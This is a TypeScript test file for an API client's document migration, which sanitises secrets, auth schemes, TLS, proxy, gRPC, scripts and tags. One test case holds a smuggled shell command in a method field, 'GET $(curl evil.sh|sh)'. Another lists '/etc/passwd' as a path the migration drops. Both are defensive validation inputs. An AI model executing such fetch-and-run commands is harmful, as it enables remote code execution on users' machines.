import { describe, expect, it } from 'vitest';
import {
  API_DOCUMENT_KIND,
  API_DOCUMENT_VERSION,
  ApiDocument,
  ApiRequest,
} from './api-client-types';
import { migrateApiDocument } from './api-document-migration';

/**
 * Builds a request as a version 1 document holds it.
 * @param values The fields to set.
 * @returns Returns the request.
 */
function request(values: Partial<ApiRequest> = {}): ApiRequest {
  return {
    id: 'r1',
    parentId: 'c1',
    name: 'Orders',
    method: 'GET',
    url: 'https://api.test/orders',
    params: [],
    headers: [],
    body: { kind: 'none', text: '', fields: [] },
    auth: { kind: 'none' },
    description: '',
    timeoutSeconds: 10,
    followRedirects: false,
    ...values,
  };
}

/**
 * Builds a version 1 document.
 * @param values The fields to set.
 * @returns Returns the document.
 */
function versionOne(values: Partial<ApiDocument> = {}): ApiDocument {
  return {
    kind: API_DOCUMENT_KIND,
    version: 1,
    folders: [{ id: 'c1', parentId: null, name: 'Shop' }],
    requests: [request()],
    environments: [{ id: 'e1', name: 'Local', variables: [] }],
    activeEnvironmentId: 'e1',
    ...values,
  };
}

describe('migrateApiDocument', () => {
  it('migrateApiDocument_readsVersionOneUnchanged_atTheVersionThisBuildWrites', () => {
    const before: ApiDocument = versionOne();

    const after: ApiDocument = migrateApiDocument(before);

    expect(API_DOCUMENT_VERSION).toBe(3);
    expect(after).toEqual({ ...before, version: 2, id: after.id });
    expect(typeof after.id).toBe('string');
  });

  describe('secrets (#1665)', () => {
    it('migrateApiDocument_keepsTheDocumentsOwnId_soMovingTheFileKeepsItsSecrets', () => {
      expect(migrateApiDocument(versionOne({ id: 'doc-1' })).id).toBe('doc-1');
    });

    it.each([
      ['none', undefined],
      ['empty', ''],
      ['not text', 42 as unknown as string],
      ['too long', 'x'.repeat(201)],
    ])('migrateApiDocument_givesADocumentAnId_whenItsIdIs_%s', (_case: string, id: unknown) => {
      const after: ApiDocument = migrateApiDocument(versionOne({ id: id as string }));

      expect(after.id).toMatch(/^[0-9a-f-]{36}$/);
    });

    it('migrateApiDocument_emptiesASecretRowsValue_soAFileCantPutAValueIntoTheKeychain', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({
          environments: [
            {
              id: 'e1',
              name: 'Local',
              variables: [
                { id: 'v1', name: 'token', value: 'written', enabled: true, secret: true },
              ],
            },
          ],
        }),
      );

      expect(after.environments[0].variables[0]).toEqual({
        id: 'v1',
        name: 'token',
        value: '',
        enabled: true,
        secret: true,
      });
    });

    it('migrateApiDocument_dropsASecretFlagThatIsNotTrue', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({
          environments: [
            {
              id: 'e1',
              name: 'Local',
              variables: [
                { id: 'v1', name: 'host', value: 'x', enabled: true, secret: 'yes' as never },
              ],
            },
          ],
        }),
      );

      expect('secret' in after.environments[0].variables[0]).toBe(false);
    });

    it('migrateApiDocument_keepsOnlyTheSecretsAnAuthsSchemeAllows_andEmptiesThem', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({
          folders: [
            {
              id: 'c1',
              parentId: null,
              name: 'Shop',
              auth: {
                kind: 'basic',
                username: 'ann',
                password: 'written',
                secrets: ['password', 'username', 'nonsense'],
              },
            },
          ],
          requests: [
            request({ auth: { kind: 'bearer', token: 'written', secrets: ['token'] } }),
            request({
              id: 'r2',
              auth: { kind: 'bearer', token: 'plain', secrets: 'token' as never },
            }),
          ],
        }),
      );

      expect(after.folders[0].auth).toEqual({
        kind: 'basic',
        username: 'ann',
        password: '',
        secrets: ['password'],
      });
      expect(after.requests[0].auth).toEqual({ kind: 'bearer', token: '', secrets: ['token'] });
      expect(after.requests[1].auth).toEqual({ kind: 'bearer', token: 'plain' });
    });
  });

  it('migrateApiDocument_withAFolderAuthAVersionTwoBuildWouldDrop_isVersionThree (#1668)', () => {
    const after: ApiDocument = migrateApiDocument(
      versionOne({
        folders: [{ id: 'c1', parentId: null, name: 'Shop', auth: { kind: 'digest' } as never }],
      }),
    );

    expect(after.version).toBe(3);
  });

  it('migrateApiDocument_aFolderAuthOfANewerBuild_isKeptAsItIs', () => {
    const newer: object = { kind: 'hawk', id: 'x' };

    const after: ApiDocument = migrateApiDocument(
      versionOne({ folders: [{ id: 'c1', parentId: null, name: 'Shop', auth: newer as never }] }),
    );

    expect(after.folders[0].auth).toEqual(newer);
  });

  it.each([
    ['a shell command', 'GET $(curl evil.sh|sh)', 'GET'],
    ['an unknown method', 'PURGE', 'GET'],
    ['not a string', 42, 'GET'],
    ['lower case', 'patch', 'PATCH'],
  ])(
    'migrateApiDocument_aMethodThatIs_%s_isReadAs_%s',
    (_name: string, written: unknown, read: string) => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({ requests: [request({ method: written as ApiRequest['method'] })] }),
      );

      expect(after.requests[0].method).toBe(read);
    },
  );

  it('migrateApiDocument_keepsACollectionsTls_andARequestsNewSettings', () => {
    const tls: NonNullable<ApiDocument['folders'][number]['tls']> = {
      clientCertificates: [
        { id: 'k', host: 'api.test', format: 'pem', certPath: '/c.pem', keyPath: '/c.key' },
      ],
      caPaths: ['/ca.pem'],
    };

    const after: ApiDocument = migrateApiDocument(
      versionOne({
        version: 2,
        folders: [{ id: 'c1', parentId: null, name: 'Shop', tls }],
        requests: [request({ verifyTls: false, maxRedirects: 5, allowHttp2: false })],
      }),
    );

    expect(after.folders[0].tls).toEqual(tls);
    expect(after.requests[0]).toMatchObject({
      verifyTls: false,
      maxRedirects: 5,
      allowHttp2: false,
    });
  });

  it('migrateApiDocument_dropsWhatIsNotTls_andTlsOnAFolder', () => {
    const after: ApiDocument = migrateApiDocument(
      versionOne({
        folders: [
          {
            id: 'c1',
            parentId: null,
            name: 'Shop',
            tls: { clientCertificates: [], caPaths: ['relative.pem'] },
          },
          {
            id: 'f1',
            parentId: 'c1',
            name: 'Nested',
            tls: { clientCertificates: [], caPaths: ['/ca.pem'] },
          },
        ],
        requests: [
          request({
            verifyTls: 'yes' as unknown as boolean,
            maxRedirects: -1,
            allowHttp2: 'no' as unknown as boolean,
          }),
          request({ id: 'r2', maxRedirects: 2.5 }),
          request({ id: 'r3', maxRedirects: 0 }),
          request({ id: 'r4', maxRedirects: 51 }),
        ],
      }),
    );

    expect(after.folders.map((folder: ApiDocument['folders'][number]) => folder.tls)).toEqual([
      undefined,
      undefined,
    ]);
    expect('tls' in after.folders[0]).toBe(false);
    expect('verifyTls' in after.requests[0]).toBe(false);
    expect('allowHttp2' in after.requests[0]).toBe(false);
    expect('maxRedirects' in after.requests[0]).toBe(false);
    expect('maxRedirects' in after.requests[1]).toBe(false);
    expect('maxRedirects' in after.requests[2]).toBe(false);
    expect('maxRedirects' in after.requests[3]).toBe(false);
  });

  it('migrateApiDocument_keepsACollectionsProxy_cleaned_andNoFoldersProxy', () => {
    const after: ApiDocument = migrateApiDocument(
      versionOne({
        folders: [
          {
            id: 'c1',
            parentId: null,
            name: 'Shop',
            proxy: {
              mode: 'custom',
              address: 'socks5h://p.test:1080',
              bypass: '',
              username: 'ann',
              password: 'leaked',
            } as never,
          },
          { id: 'f1', parentId: 'c1', name: 'Inner', proxy: { mode: 'none' } },
          { id: 'c2', parentId: null, name: 'Odd', proxy: { mode: 'sideways' } as never },
        ],
      }),
    );

    expect(after.folders).toEqual([
      {
        id: 'c1',
        parentId: null,
        name: 'Shop',
        proxy: { mode: 'custom', address: 'socks5h://p.test:1080', bypass: '', username: 'ann' },
      },
      { id: 'f1', parentId: 'c1', name: 'Inner' },
      { id: 'c2', parentId: null, name: 'Odd' },
    ]);
  });

  describe('auth the main process applies (#1668)', () => {
    it.each([
      [
        'OAuth 2.0',
        {
          kind: 'oauth2',
          grant: 'password',
          tokenUrl: 'https://t',
          pkce: false,
          clientAuth: 'body',
        },
        {
          kind: 'oauth2',
          grant: 'password',
          authUrl: '',
          tokenUrl: 'https://t',
          clientId: '',
          clientSecret: '',
          scope: '',
          username: '',
          password: '',
          pkce: false,
          clientAuth: 'body',
        },
      ],
      [
        'OAuth 2.0 with nonsense choices',
        { kind: 'oauth2', grant: 'implicit', tokenUrl: 7, clientAuth: 'x' },
        expect.objectContaining({
          grant: 'client-credentials',
          tokenUrl: '',
          pkce: true,
          clientAuth: 'basic',
        }),
      ],
      [
        'Digest',
        { kind: 'digest', username: 'u' },
        { kind: 'digest', username: 'u', password: '' },
      ],
      [
        'AWS Signature',
        { kind: 'aws-sigv4', region: 'eu-west-2', unsignedPayload: 'yes' },
        expect.objectContaining({ region: 'eu-west-2', unsignedPayload: false, sessionToken: '' }),
      ],
      [
        'OAuth 1.0a',
        { kind: 'oauth1', signatureMethod: 'RSA-SHA1', consumerKey: 'k' },
        expect.objectContaining({ signatureMethod: 'HMAC-SHA1', consumerKey: 'k', realm: '' }),
      ],
    ])(
      'migrateApiDocument_%s_isCleanedOnAFolderAndARequest',
      (_case: string, written: object, read: unknown) => {
        const after: ApiDocument = migrateApiDocument(
          versionOne({
            version: 2,
            folders: [{ id: 'c1', parentId: null, name: 'Shop', auth: written as never }],
            requests: [request({ auth: written as never })],
          }),
        );

        expect([after.folders[0].auth, after.requests[0].auth]).toEqual([read, read]);
      },
    );

    it('migrateApiDocument_aRequestsAuthOfANewerBuild_isKeptAsItIs', () => {
      const newer: object = { kind: 'ntlm', domain: 'CORP' };

      const after: ApiDocument = migrateApiDocument(
        versionOne({ version: 2, requests: [request({ auth: newer as never })] }),
      );

      expect(after.requests[0].auth).toEqual(newer);
    });
  });

  it('migrateApiDocument_keepsARequestsKindOperationAndMessages_withoutANewVersion', () => {
    const graphql: ApiRequest = request({
      id: 'g',
      kind: 'graphql',
      graphql: { query: '{ me { id } }', variables: '{}', operationName: '' },
    });
    const socket: ApiRequest = request({
      id: 'w',
      kind: 'websocket',
      messages: [{ id: 'm1', name: 'Hello', format: 'json', text: '{"hi":1}' }],
    });

    const after: ApiDocument = migrateApiDocument(versionOne({ requests: [graphql, socket] }));

    expect(after.version).toBe(2);
    expect(after.requests).toEqual([graphql, socket]);
  });

  it('migrateApiDocument_keepsAKindFromANewerBuild_asItWasWritten', () => {
    const after: ApiDocument = migrateApiDocument(
      versionOne({ requests: [request({ kind: 'mqtt' as never })] }),
    );

    expect(after.requests[0].kind as string).toBe('mqtt');
  });

  it('migrateApiDocument_dropsAMalformedOperation_andMessagesThatArentOnes', () => {
    const after: ApiDocument = migrateApiDocument(
      versionOne({
        requests: [
          request({
            kind: 'graphql',
            graphql: { query: 42 } as never,
            messages: [
              { id: 'm1', name: 'Ok', format: 'binary', text: 'AQI=' },
              { id: 'm2', name: 'Odd', format: 'smoke', text: '' } as never,
              'nonsense' as never,
            ],
          }),
          request({ id: 'r2', graphql: { query: 'query Q { a }', variables: 7 } as never }),
        ],
      }),
    );

    expect(after.requests[0].graphql).toBeUndefined();
    expect(after.requests[0].messages).toEqual([
      { id: 'm1', name: 'Ok', format: 'binary', text: 'AQI=' },
    ]);
    expect(after.requests[1].graphql).toEqual({
      query: 'query Q { a }',
      variables: '',
      operationName: '',
    });
  });

  it('migrateApiDocument_keepsAGrpcCallAndASoapPart_cleaningWhatIsntOne', () => {
    const after: ApiDocument = migrateApiDocument(
      versionOne({
        requests: [
          request({
            kind: 'grpc',
            grpc: {
              source: 'proto',
              protoFiles: ['/protos/a.proto', '/etc/passwd', 'relative.proto'],
              service: 'demo.Greeter',
              method: 7,
              message: '{}',
            } as never,
          }),
          request({
            kind: 'soap',
            soap: { version: '1.2', action: 'urn:a', wsdl: 'http://svc/?wsdl' },
          }),
          request({ kind: 'grpc', grpc: { source: 'ftp' } as never }),
          request({ kind: 'soap', soap: { version: '2.0', action: 'x' } as never }),
        ],
      }),
    );

    expect(after.version).toBe(2);
    expect(after.requests[0].grpc).toEqual({
      source: 'proto',
      protoFiles: ['/protos/a.proto'],
      service: 'demo.Greeter',
      method: '',
      message: '{}',
    });
    expect(after.requests[1].soap).toEqual({
      version: '1.2',
      action: 'urn:a',
      wsdl: 'http://svc/?wsdl',
    });
    expect('grpc' in after.requests[2]).toBe(false);
    expect('soap' in after.requests[3]).toBe(false);
  });

  describe('variable scopes (#1667)', () => {
    it('migrateApiDocument_keepsVariablesHeadersAuthAndABase_whereTheyAreWhatTheyClaim', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({
          version: 2,
          folders: [
            {
              id: 'c1',
              parentId: null,
              name: 'Shop',
              variables: [{ id: 'v1', name: 'host', value: 'h', enabled: true }],
              headers: [{ id: 'h1', name: 'X-Tenant', value: 'shop', enabled: false }],
              auth: { kind: 'bearer', token: '{{token}}' },
            },
            { id: 'f1', parentId: 'c1', name: 'Orders', auth: { kind: 'inherit' } },
          ],
          requests: [
            request({
              auth: { kind: 'inherit' },
              variables: [{ id: 'v2', name: 'page', value: '1', enabled: true }],
            }),
          ],
          environments: [
            { id: 'e1', name: 'Local', variables: [], baseId: 'e2' },
            { id: 'e2', name: 'Base', variables: [] },
          ],
        }),
      );

      expect(after.folders[0]).toMatchObject({
        variables: [{ id: 'v1', name: 'host', value: 'h', enabled: true }],
        headers: [{ id: 'h1', name: 'X-Tenant', value: 'shop', enabled: false }],
        auth: { kind: 'bearer', token: '{{token}}' },
      });
      expect(after.folders[1].auth).toEqual({ kind: 'inherit' });
      expect(after.requests[0]).toMatchObject({
        auth: { kind: 'inherit' },
        variables: [{ id: 'v2', name: 'page', value: '1', enabled: true }],
      });
      expect(after.environments[0].baseId).toBe('e2');
    });

    it('migrateApiDocument_dropsWhatIsNotAVariableListAnAuthOrABase', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({
          folders: [
            {
              id: 'c1',
              parentId: null,
              name: 'Shop',
              variables: 'nope' as never,
              headers: [
                { name: 1, value: 'x' },
                { name: 'Kept', value: 'y' },
              ] as never,
              // Not an auth at all: an auth of an unknown scheme is kept (#1668).
              auth: 'bearer' as never,
            },
          ],
          environments: [
            { id: 'e1', name: 'Self', variables: [], baseId: 'e1' },
            { id: 'e2', name: 'Odd', variables: [], baseId: 7 as never },
          ],
        }),
      );

      expect('variables' in after.folders[0]).toBe(false);
      expect('auth' in after.folders[0]).toBe(false);
      expect(after.folders[0].headers).toHaveLength(1);
      expect(after.folders[0].headers?.[0]).toMatchObject({
        name: 'Kept',
        value: 'y',
        enabled: true,
      });
      expect(typeof after.folders[0].headers?.[0].id).toBe('string');
      expect('baseId' in after.environments[0]).toBe(false);
      expect('baseId' in after.environments[1]).toBe(false);
    });

    it('migrateApiDocument_keepsAFieldItDoesNotKnowOnAVariable_soANewerFlagSurvives', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({
          requests: [
            request({
              variables: [
                { id: 'v1', name: 'token', value: 'x', enabled: true, other: 1 } as never,
              ],
            }),
          ],
        }),
      );

      expect(after.requests[0].variables?.[0]).toMatchObject({ other: 1 });
    });
  });

  describe('tests and scripts (#1669)', () => {
    it('migrateApiDocument_keepsAssertionsAndScripts_thatAreWhatTheyClaim', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({
          requests: [
            request({
              assertions: [
                { id: 'a', subject: 'res.status', operator: 'eq', value: '200', enabled: true },
              ],
              preRequestScript: 'pre()',
              postResponseScript: 'post()',
            }),
          ],
        }),
      );

      expect(after.requests[0]).toMatchObject({
        assertions: [
          { id: 'a', subject: 'res.status', operator: 'eq', value: '200', enabled: true },
        ],
        preRequestScript: 'pre()',
        postResponseScript: 'post()',
      });
    });

    it('migrateApiDocument_dropsWhatIsNot', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({
          requests: [
            request({
              assertions: [
                { subject: 'res.status', operator: 'explode', value: '1' },
                { subject: 7, operator: 'eq' },
                'nonsense',
                { subject: 'res.body.id', operator: 'isDefined' },
              ] as never,
              preRequestScript: 42 as never,
              postResponseScript: 'x'.repeat(300_000),
            }),
          ],
        }),
      );

      expect(after.requests[0].assertions?.[0].id).not.toBe('');
      expect(after.requests[0].assertions).toMatchObject([
        {
          subject: 'res.body.id',
          operator: 'isDefined',
          value: '',
          enabled: true,
        },
      ]);
      expect('preRequestScript' in after.requests[0]).toBe(false);
      expect('postResponseScript' in after.requests[0]).toBe(false);
    });
  });

  describe('tags (#1670)', () => {
    it('migrateApiDocument_keepsARequestsTags_cleaned', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({ requests: [request({ tags: [' smoke ', 'smoke', 3 as never, 'orders'] })] }),
      );

      expect(after.requests[0].tags).toEqual(['smoke', 'orders']);
    });

    it('migrateApiDocument_dropsTagsThatAreNotAList_orAreEmpty', () => {
      const after: ApiDocument = migrateApiDocument(
        versionOne({
          requests: [request({ tags: 'smoke' as never }), request({ tags: ['', ' '] })],
        }),
      );

      expect('tags' in after.requests[0]).toBe(false);
      expect('tags' in after.requests[1]).toBe(false);
    });
  });
});
